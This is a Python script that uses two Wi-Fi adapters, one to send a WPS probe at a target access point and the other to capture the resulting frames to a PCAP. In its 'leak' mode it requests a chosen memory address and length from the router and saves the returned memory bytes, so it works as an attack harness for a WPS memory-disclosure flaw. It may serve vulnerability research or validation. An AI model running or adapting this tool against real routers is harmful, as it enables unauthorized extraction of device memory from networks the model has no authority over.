#!/usr/bin/env python3
"""Capture real 802.11 frames from a second radio during one WPS probe."""

from __future__ import annotations

import argparse
import asyncio
import hashlib
import time
from collections import Counter
from pathlib import Path

from wifit3.models import AccessPoint
from wifit3.persist.pcap import write_pcap

from adapter_discovery import available_cards
from wifit3_wpsplinter import fire


def select_card(cards, name: str):
    matches = [card for card in cards if name.lower() in
               f"{card.name} {card.description}".lower()]
    if len(matches) != 1:
        raise ValueError(f"Expected one card matching {name!r}; found {[c.name for c in matches]}")
    return matches[0]


def _supports_channel(card, channel: int) -> bool:
    return channel in getattr(card.driver, "SUPPORTED_CHANNELS", ())


def _can_transmit_wps(card) -> bool:
    mode = getattr(getattr(card.driver, "FAKE_MAC", None), "value", "")
    return mode in {"spoofable", "fixed_mac"}


def select_pair(cards, transmit_card: str, capture_card: str, *, channel: int):
    if transmit_card == "auto":
        eligible = [card for card in cards if _supports_channel(card, channel)
                    and _can_transmit_wps(card)]
        if not eligible:
            raise ValueError("No adapter supports active monitor and the target channel")
        transmitter = eligible[0]
    else:
        transmitter = select_card(cards, transmit_card)
        if not _can_transmit_wps(transmitter):
            raise ValueError(f"{transmitter.name} does not support active monitor for WPS")
        if not _supports_channel(transmitter, channel):
            raise ValueError(f"{transmitter.name} does not support channel {channel}")

    if capture_card == "auto":
        monitors = [card for card in cards if card.instance_key != transmitter.instance_key
                    and _supports_channel(card, channel)]
        if not monitors:
            raise ValueError("A second adapter on the target channel is required for the PCAP")
        monitor = monitors[0]
    else:
        monitor = select_card(cards, capture_card)
        if not _supports_channel(monitor, channel):
            raise ValueError(f"{monitor.name} does not support channel {channel}")
    if monitor.instance_key == transmitter.instance_key:
        raise ValueError("Capture and transmit cards must be different physical adapters")
    return transmitter, monitor


async def tune_monitor(monitor, channel: int) -> None:
    # Older wifit3 returns bool; newer versions return None and raise on failure.
    if await monitor.set_channel(channel) is False:
        raise RuntimeError(f"Could not tune capture card {monitor.name} to channel {channel}")


async def open_pair(cards, transmit_card: str, capture_card: str, *, channel: int):
    """Open two distinct usable radios, trying other automatic choices on USB failure."""
    preferred_tx, preferred_rx = select_pair(
        cards, transmit_card, capture_card, channel=channel)
    transmitters = ([preferred_tx] if transmit_card != "auto" else
                    [preferred_tx] + [card for card in cards if card is not preferred_tx
                                      and _supports_channel(card, channel)
                                      and _can_transmit_wps(card)])
    monitors = ([preferred_rx] if capture_card != "auto" else
                [preferred_rx] + [card for card in cards if card is not preferred_rx
                                  and _supports_channel(card, channel)])
    failures: dict[str, str] = {}
    for monitor in monitors:
        if monitor.name in failures:
            continue
        try:
            if not await monitor.connect():
                raise RuntimeError("connect returned False")
            await tune_monitor(monitor, channel)
        except Exception as exc:
            failures[monitor.name] = str(exc)
            print(f"Skipping capture adapter {monitor.name}: {exc}", flush=True)
            await monitor.close()
            continue
        for transmitter in transmitters:
            if transmitter.instance_key == monitor.instance_key or transmitter.name in failures:
                continue
            try:
                if not await transmitter.connect():
                    raise RuntimeError("connect returned False")
                print(f"Using {transmitter.name} for WPS and {monitor.name} for capture", flush=True)
                return transmitter, monitor
            except Exception as exc:
                failures[transmitter.name] = str(exc)
                print(f"Skipping transmit adapter {transmitter.name}: {exc}", flush=True)
                await transmitter.close()
        await monitor.close()
    detail = "; ".join(f"{name}: {error}" for name, error in failures.items())
    raise RuntimeError(f"No accessible adapter pair on channel {channel}: {detail}")


async def run(args: argparse.Namespace) -> int:
    if args.out.exists():
        raise FileExistsError(f"Refusing to overwrite an existing capture: {args.out}")
    if args.raw_out and args.raw_out.exists():
        raise FileExistsError(f"Refusing to overwrite an existing memory read: {args.raw_out}")
    cards = await asyncio.to_thread(available_cards)
    transmitter, monitor = await open_pair(
        cards, args.transmit_card, args.capture_card, channel=args.channel)
    args.selected_transmit_card = transmitter.name
    args.selected_capture_card = monitor.name

    records: list[tuple[bytes, float]] = []
    counts: Counter[str] = Counter()
    bssid = args.bssid.lower()

    def received(pkt) -> None:
        if pkt.bssid.lower() == bssid and pkt.raw:
            records.append((bytes(pkt.raw), time.time()))
            counts[pkt.type] += 1

    try:
        if getattr(args, "pair_callback", None):
            args.pair_callback(transmitter, monitor)
        monitor.register_rx_callback(received)
        try:
            print(f"Capturing {bssid} on {monitor.name}, channel {args.channel}", flush=True)
            await asyncio.sleep(args.pre_roll)
            ap = AccessPoint(bssid=bssid, ssid=args.ssid,
                             channel=args.channel, wps=True)
            result = await fire(
                transmitter, ap, mode=args.mode,
                next_frag=args.address if args.mode == "leak" else None,
                frag_size=args.length, wait=args.wait,
            )
            args.probe_reply = result.reply
            args.probe_associated = result.assoc
            print(f"Probe: assoc={result.assoc}, frames_sent={result.frames_sent}, "
                  f"reply={result.reply}", flush=True)
            if result.leaked:
                print(f"Memory response: {len(result.leaked)} bytes", flush=True)
                if args.raw_out:
                    args.raw_out.parent.mkdir(parents=True, exist_ok=True)
                    args.raw_out.write_bytes(result.leaked)
                    print(f"Raw memory: {args.raw_out}, SHA-256 "
                          f"{hashlib.sha256(result.leaked).hexdigest()}", flush=True)
            await asyncio.sleep(args.post_roll)
        finally:
            monitor.unregister_rx_callback(received)
    finally:
        await transmitter.close()
        await monitor.close()

    args.out.parent.mkdir(parents=True, exist_ok=True)
    count = write_pcap(args.out, records)
    digest = hashlib.sha256(args.out.read_bytes()).hexdigest()
    print(f"PCAP: {args.out} ({count} observed frames, SHA-256 {digest})")
    print(f"Frame types: {dict(counts)}")
    successful = ("FRAG_ACK" in result.reply if args.mode == "cap"
                  else len(result.leaked) == args.length)
    return 0 if count and successful else 1


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", required=True)
    parser.add_argument("--channel", type=int, required=True)
    parser.add_argument("--capture-card", default="auto")
    parser.add_argument("--transmit-card", default="auto")
    parser.add_argument("--mode", choices=("cap", "leak"), default="cap")
    parser.add_argument("--address", type=lambda s: int(s, 0), default=0x44d158)
    parser.add_argument("--length", type=int, default=512)
    parser.add_argument("--wait", type=float, default=8.0)
    parser.add_argument("--pre-roll", type=float, default=2.0)
    parser.add_argument("--post-roll", type=float, default=2.0)
    parser.add_argument("--out", type=Path, required=True)
    parser.add_argument("--raw-out", type=Path,
                        help="save the returned memory bytes when --mode leak succeeds")
    args = parser.parse_args()
    if not 1 <= args.length <= 1398:
        parser.error("--length must be between 1 and 1398")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
